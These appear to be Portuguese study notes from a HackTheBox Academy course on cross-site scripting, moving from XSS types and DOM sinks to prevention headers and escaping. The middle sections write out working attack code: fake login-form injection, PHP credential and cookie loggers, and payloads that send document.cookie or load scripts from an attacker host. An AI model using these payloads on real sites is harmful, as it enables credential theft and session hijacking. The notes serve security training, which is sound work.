# XSS

## 1. Tipos de XSS

- **Stored (Persistent) XSS**: o tipo mais crítico, que ocorre quando um input de usuário é armazenado no banco de dados e então exibido no frontend.

- **Reflected (Non-Persistent) XSS**: ocorre quando um input de usuário é exibido na página após ser processado pelo servidor backend, mas sem ser armazenado.

- **DOM-based XSS**: outro tipo de de Non-Persistent XSS, mas vale notar que DOM-based XSS **não passa pelo backend** - o input é procesado inteiramente no browser.


## 2. Stored XSS

`<script>alert(window.origin)</script>`

Usamos esse payload para testar se não há sanitização do input. Se não houver, recebemos um alerta com a URL da página.

**Payloads alternativos**:

```html
<img src="" onerror=alert(window.origin)>
<svg onload=alert(window.origin)>
<details open ontoggle=alert(window.origin)>
```


## 3. Reflected XSS

É um dos tipos de Non-Persistent XSS, só que esse é processado no backend e devolvido para o front sem armazenar no banco de dados.

```text
GET /search?q=<script>alert(1)</script>
→ servidor reflete o parâmetro na resposta HTML
→ browser executa o script
```

**Nota**: Reflected XSS exige que a vítima clique em um link malicioso (ou seja redirecionada). Stored XSS não exige interação - o payload já está armazenado.


## 4. DOM XSS

Ele é Non-Persistent, mas é totalmente processado client-side.

Podemos rodar o servidor exemplo e, para testar DOM-based, adicionar o item `test`.

Se abrirmos a tab Network do DevTools, e adicionar novamente `test`, podemos notar que nenhuma request HTTP será feita.

Vemos que o parâmetro de input na URL está usando um hashtag para o item que adicionamos, o que quer dizer que esse é um parâmetro client-side que é totalmente processado no browser. Isso indica que o input está sendo processado no client-side via JavaScript e nunca chega no back-end; sendo assim, um `DOM-based XSS`.

Além disso, se olharmos no source da página, vamos notar que nossa string `test` não poderá ser encontrada. Isso porque o código JavaScript está atualizando a página quando clicamos em `Add`, que é depois que a página é obtida pelo browser, por isso, a base page source não exibirá nosso input e se nós refrescarmos a página, não será retida (ou seja, `Non-Persistent`). Podemos ainda visualizar a página renderizada com a Web Inspector tool.


## 5. Source & Sink

Para entender melhor a natureza do DOM-based XSS, devemos entender o conceito de `Source` e `Sink` do objeto exibido na página. O `Source` é o objeto JavaScript que recebe o input do usuário, e isso pode ser qualquer parâmetro de input como um parâmetro de URL ou um campo de input.

Por outro lado, o `Sink` é a função que escreve o input do usuário para o objeto do DOM na página. Se a função `Sink` não sanitiza apropriadamente o input do usuário, a aplicação pode ficar vulnerável a ataque XSS.

Algumas das funções JavaScript mais usadas para escrever para objetos do DOM:

- `document.write()`
- `DOM.innerHTML`
- `DOM.outerHTML`

Algumas das funções de bibliotecas do `jQuery` que escrevem para objetos do DOM:

- `add()`
- `after()`
- `append()`

Outros sinks comuns:

- `document.writeln()`
- `document.domain`
- `element.insertAdjacentHTML()`
- `element.outerHTML`
- `jQuery.html()`, `jQuery.parseHTML()`, `jQuery.prepend()`, `jQuery.before()`, `jQuery.insertAfter()`, `jQuery.replaceAll()`, `jQuery.replaceWith()`
- `location.href` (sink de navegação)
- `eval()`, `setTimeout()`, `setInterval()` (sinks de execução)

**Exemplo de código `script.js`**:

```javascript
var pos = document.URL.indexOf("task=");
var task = document.URL.substring(pos + 5, document.URL.length);
```

Abaixo dessas linhas, a página usa `innerHTML` para escrever a variável `task` no DOM do `todo`:

```javascript
document.getElementById("todo").innerHTML = "<b>Next Task:</b> " + decodeURIComponent(task);
```

O `Source` é `document.URL` (parâmetro `task=`), o `Sink` é o `innerHTML`. Como `innerHTML` não sanitiza, a página é vulnerável a DOM XSS.


## 6. Ataques DOM

Se tentarmos um payload XSS que usamos anteriormente, veremos que não será executado. Isso é porque a função `innerHTML` não permite o uso de tags `<script>` dentro dela como um recurso de segurança. Ainda sim, há muitos outros payload XSS que usamos que não contém `<script>`, como o seguinte:

```html
<img src="" onerror=alert(window.origin)>
```

**Outros payloads sem `<script>`**:

```html
<svg onload=alert(window.origin)>
<details open ontoggle=alert(window.origin)>
<iframe src="javascript:alert(window.origin)">
<body onload=alert(window.origin)>
```

## 7. Identificando XSS - Automated Discovery

Ferramentas:

- `XSS Strike`: https://github.com/s0md3v/XSStrike
- `Brute XSS`: https://github.com/rajeshmajumdar/BruteXSS
- `XSSer`: https://github.com/epsylon/xsser

```bash
k1m3t@htb[/htb]$ git clone https://github.com/s0md3v/XSStrike.git
k1m3t@htb[/htb]$ cd XSStrike
k1m3t@htb[/htb]$ pip install -r requirements.txt
k1m3t@htb[/htb]$ python xsstrike.py
```

**Executando o xsstrike**

```bash
python xsstrike.py -u "http://SERVER_IP:PORT/index.php?task=test"
```


## 8. Discovery Manual

- `PayloadAllTheThings`: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XSS%20Injection/README.md

- `Payload-Box`: https://github.com/payload-box/xss-payload-list


## 9. Code Review

https://academy.hackthebox.com/course/preview/secure-coding-101-javascript

https://academy.hackthebox.com/course/preview/whitebox-pentesting-101-command-injection


## 10. Defacement

É usado mais com Stored XSS.

**Alterar background color**:

```html
<script>document.body.style.background = "#141d2b"</script>
```

**Alterar background**:

```html
<script>document.body.background = "https://www.hackthebox.eu/images/logo-htb.svg"</script>
```

**Alterar título da página**:

```html
<script>document.title = 'HackTheBox Academy'</script>
```

**Alterar texto da página**:

```javascript
document.getElementById("todo").innerHTML = "New Text"
```

**Funções jQuery**:

```javascript
$("#todo").html('New Text');
```

**"Pegar emprestado" da página do HTB**:

```html
<script>document.getElementsByTagName('body')[0].innerHTML = '<center><h1 style="color: white">Cyber Security Training</h1><p style="color: white">by <img src="https://academy.hackthebox.com/images/logo-htb.svg" height="25px" alt="HTB Academy"> </p></center>'</script>
```


## 11. Phishing

Um outro tipo muito comum de ataque XSS é um ataque phishing. Ataques phishing atacam usuário utilizando aparentemente informação legítima para enganar as vítimas para enviar seus dados sensíveis para o atacante. Uma forma comum de phishing XSS é através de injetar forms falsos de login que enviam os detalhes de login para o servidor do atacante, que pode então ser usado para logar comom se forsse a vítima e tomar controle de suas contas e dados sensíveis.

Além do mais, suponha que nós identificamos uma vulnerabilidade XSS em uma aplicação web para uma empresa em particular. Nesse caso, podemos usar esse ataque como um exercício de simulação de phishing, que pode também nos ajudar a avaliar o awarenesse de segurança dos funcionários da empresa, especialmente se eles confiam na aplicação web e não esperam que ela os causem dano.


## 12. XSS Discovery (phishing)

Começamos tentando encontrar o XSS na aplicação em `/phishing`. Quando visitamos o website, vemos que é somente um visualizador de imagem online, onde nós colocamos a URL da imagem e a aplicação exibe.

A partir daqui, podemos utilizar os payloads de acordo com o tipo de XSS que encontramos aqui.

```text
http://SERVER_IP/phishing/index.php?url=<script>alert(1)</script>
```

Se o alerta aparecer, é Reflected XSS. Se o payload for armazenado e exibido depois, é Stored XSS.


## 13. Login Form Injection

```html
<h3>Please login to continue</h3>
<form action=http://OUR_IP>
    <input type="username" name="username" placeholder="Username">
    <input type="password" name="password" placeholder="Password">
    <input type="submit" name="submit" value="Login">
</form>
```

Se usarmos isso num XSS Reflected, vamos ver que ainda há os compornentes persistidos na página, o que acaba tornando nosso phishing fraco.

Para mudar isso, vamos "limpar" a página e deixar só o nosso form.


## 14. Limpando

```javascript
document.getElementById('urlform').remove();
```

```javascript
document.write('<h3>Please login to continue</h3><form action=http://OUR_IP><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();
```

Comentando o resto:

```javascript
document.write('<h3>Please login to continue</h3><form action=http://OUR_IP><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove(); <!--
```

**Nota**: `<!--` no final funciona para comentar o resto do HTML, mas em JavaScript puro pode causar erro de sintaxe se não estiver dentro de uma string. No contexto do payload, funciona porque o `document.write` injeta HTML, e o `<!--` é interpretado pelo parer HTML como comentário. Vale testar no lab.


## 15. Roubando credenciais


Colocar um listener com netcat:

```bash
k1m3t@htb[/htb]$ sudo nc -lvnp 80
listening on [any] 80 ...
```

Saída:

```bash
connect to [10.10.XX.XX] from (UNKNOWN) [10.10.XX.XX] XXXXX
GET /?username=test&password=test&submit=Login HTTP/1.1
Host: 10.10.XX.XX
```

Contudo, só estamos escutando com netcat. Isso não vai lidar com a request de forma correta e a vítima vai ver algo como `Unable to connect`, o que pode levantar suspeita.

Então, vamos usar um PHP básico para logar as credenciais e retornar para a vítima a página original sem qualquer injection.

```php
<?php
if (isset($_GET['username']) && isset($_GET['password'])) {
    $file = fopen("creds.txt", "a+");
    fputs($file, "Username: {$_GET['username']} | Password: {$_GET['password']}\n");
    header("Location: http://SERVER_IP/phishing/index.php");
    fclose($file);
    exit();
}
?>
```

Subindo nosso server:

```bash
k1m3t@htb[/htb]$ mkdir /tmp/tmpserver
k1m3t@htb[/htb]$ cd /tmp/tmpserver
k1m3t@htb[/htb]$ vi index.php #at this step we wrote our index.php file
k1m3t@htb[/htb]$ sudo php -S 0.0.0.0:80
PHP 7.4.15 Development Server (http://0.0.0.0:80) started
```

## 16. Session Hijacking - como testar

```html
<script src="http://OUR_IP/script.js"></script>
```

Para testar qual campo está vulnerável, podemos trocar o nome do script pelo nome do campo. Dessa forma, vamos testar campo por campo até sabermos qual deles fará uma request para o nosso servidor.


```html
<script src="http://OUR_IP/username"></script>
```

```html
<script src=http://OUR_IP/fullname></script>
```

```html
<script src=http://OUR_IP></script>
'><script src=http://OUR_IP></script>
"><script src=http://OUR_IP></script>
javascript:eval('var a=document.createElement(\'script\');a.src=\'http://OUR_IP\';document.body.appendChild(a)')
<script>function b(){eval(this.responseText)};a=new XMLHttpRequest();a.addEventListener("load", b);a.open("GET", "//OUR_IP");a.send();</script>
<script>$.getScript("http://OUR_IP")</script>
```

## 17. Session Hijacking - payloads

```javascript
document.location='http://OUR_IP/index.php?c='+document.cookie;
```

```javascript
new Image().src='http://OUR_IP/index.php?c='+document.cookie;
```

Contudo, na maioria das vezes há mais de um cookie e quando chegar ao nosso servidor, não saberemos diferenciar qual é qual... Por isso, podemos escrever um script php para separar todos os cookies por linhas.

```php
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>
```

```javascript
new Image().src = 'http://10.10.15.196:8080/index.php?c=' + document.cookie;
```

```javascript
fetch('http://OUR_IP/index.php?c=' + document.cookie);
```

**`HttpOnly` - quando o cookie não é acessível**

Se o cookie tiver a flag `HttpOnly`, `document.cookie` não o retorna. Nesse caso, o session hijacking via XSS não funciona para esse cookie específico. Vale verificar os headers da resposta (`Set-Cookie`) para saber se `HttpOnly` está presente.


## 18. Prevenção contra XSS

Se input do usuário for para qualquer uma das funções abaixo, o código estará vulnerável a XSS:

- `DOM.innerHTML`
- `DOM.outerHTML`
- `document.write()`
- `document.writeln()`
- `document.domain`

Funções jQuery:

- `html()`
- `parseHTML()`
- `add()`
- `append()`
- `prepend()`
- `after()`
- `insertAfter()`
- `before()`
- `insertBefore()`
- `replaceAll()`
- `replaceWith()`

Outros sinks:

- `element.insertAdjacentHTML()`
- `location.href` (navegação)
- `eval()`, `setTimeout()`, `setInterval()`


## 19. Back-end

O backend também deve estar protegido contra XSS. Tem que ter input validation/sanitization para evitar stored e reflected XSS.

Exemplo de sanitização:

```
// PHP — htmlspecialchars
echo htmlspecialchars($input, ENT_QUOTES, 'UTF-8');

// Node.js — escape-html
const escapeHtml = require('escape-html');
res.send(escapeHtml(input));
```

Sanitização no backend não protege contra DOM XSS (que é client-side). Para DOM XSS, a defesa é no código JavaScript (usar `textContent` em vez de `innerHTML`, ou sanitizar com DOMPurify).


## 20. Configuração do Servidor

- usar HTTPS em todo o domínio
- usar cabeçalhos de prevenção de XSS
- usar o Content-Type apropriado, como `X-Content-Type-Options=nosniff`
- usar `Content-Security-Policy` como `script-src 'self'`, que permite carregar somente scripts locais
- usar `HttpOnly` e `Secure` para evitar que o javascript leia cookies e somente transporte-so sob HTTPS


Exemplo de CSP completa:

```
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'
```

Exemplo de header `Set-Cookie`:

```
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict
```

**Nota**: `HttpOnly` impede `document.cookie` de ler o cookie; `Secure` impede transporte fora de HTTPS; `SameSite` mitiga CSRF.